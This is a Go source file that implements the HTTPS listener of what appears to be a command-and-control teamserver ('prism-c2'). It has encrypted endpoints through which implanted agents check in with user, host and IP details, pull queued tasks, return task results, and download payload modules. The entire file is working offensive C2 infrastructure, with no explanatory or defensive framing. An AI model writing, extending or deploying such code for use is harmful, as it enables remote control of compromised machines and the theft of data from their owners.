package listeners

import (
	"encoding/binary"
	"encoding/hex"
	"io"
	"log"
	"net/http"

	"github.com/prism-c2/teamserver/internal/agents"
	"github.com/prism-c2/teamserver/internal/crypto"
	"github.com/prism-c2/teamserver/internal/modules"
	"github.com/prism-c2/teamserver/internal/tasks"
)

type HTTPS struct {
	addr     string
	certFile string
	keyFile  string
	store    *agents.Store
	queue    *tasks.Queue
	modules  *modules.Store
	crypto   *crypto.Context
}

func NewHTTPS(addr, certFile, keyFile string, store *agents.Store, queue *tasks.Queue, mods *modules.Store, c *crypto.Context) *HTTPS {
	return &HTTPS{
		addr:     addr,
		certFile: certFile,
		keyFile:  keyFile,
		store:    store,
		queue:    queue,
		modules:  mods,
		crypto:   c,
	}
}

func (l *HTTPS) Start() error {
	mux := http.NewServeMux()
	mux.HandleFunc("/api/v1/status", l.handleCheckin)
	mux.HandleFunc("/api/v1/tasks", l.handleTasks)
	mux.HandleFunc("/api/v1/results", l.handleResults)
	mux.HandleFunc("/api/v1/modules", l.handleModules)
	return http.ListenAndServeTLS(l.addr, l.certFile, l.keyFile, mux)
}

func (l *HTTPS) readDecrypt(r *http.Request) ([]byte, error) {
	body, err := io.ReadAll(io.LimitReader(r.Body, 4*1024*1024))
	if err != nil {
		return nil, err
	}
	return l.crypto.Decrypt(body)
}

func (l *HTTPS) encryptWrite(w http.ResponseWriter, data []byte) {
	enc, err := l.crypto.Encrypt(data)
	if err != nil {
		http.Error(w, "", http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Write(enc)
}

func (l *HTTPS) handleCheckin(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	data, err := l.readDecrypt(r)
	if err != nil {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	agent, err := l.store.Register(data, r.RemoteAddr)
	if err != nil || agent == nil {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	log.Printf("[+] Agent checkin: %s (%s@%s) from %s", agent.ID, agent.Username, agent.Hostname, agent.ExtIP)
	w.WriteHeader(http.StatusOK)
}

func (l *HTTPS) handleTasks(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	data, err := l.readDecrypt(r)
	if err != nil || len(data) < 16 {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	agentID := hex.EncodeToString(data[:16])
	l.store.Touch(agentID)

	serialized := l.queue.Serialize(agentID, data[:16])
	if serialized == nil {
		w.WriteHeader(http.StatusNoContent)
		return
	}

	l.encryptWrite(w, serialized)
}

func (l *HTTPS) handleResults(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	data, err := l.readDecrypt(r)
	if err != nil {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	// RESULT_HEADER: agent_id(16) + task_id(4) + status(4) + data_len(4)
	if len(data) < 28 {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	agentID := hex.EncodeToString(data[:16])
	taskID := binary.LittleEndian.Uint32(data[16:20])
	status := binary.LittleEndian.Uint32(data[20:24])
	dataLen := binary.LittleEndian.Uint32(data[24:28])

	var resultData []byte
	if dataLen > 0 && len(data) >= int(28+dataLen) {
		resultData = data[28 : 28+dataLen]
	}

	result := &tasks.Result{
		TaskID:  taskID,
		AgentID: agentID,
		Status:  status,
		Data:    resultData,
	}
	l.queue.StoreResult(result)

	statusStr := "SUCCESS"
	if status != 0 {
		statusStr = "ERROR"
	}
	log.Printf("[*] Result from %s task=%d status=%s len=%d", agentID[:8], taskID, statusStr, dataLen)

	w.WriteHeader(http.StatusOK)
}

func (l *HTTPS) handleModules(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}

	data, err := l.readDecrypt(r)
	if err != nil {
		http.Error(w, "", http.StatusBadRequest)
		return
	}

	modName := string(data)
	modData, err := l.modules.Get(modName)
	if err != nil {
		log.Printf("[!] Module request for %q failed: %v", modName, err)
		http.Error(w, "", http.StatusNotFound)
		return
	}

	log.Printf("[*] Serving module %q (%d bytes)", modName, len(modData))
	l.encryptWrite(w, modData)
}
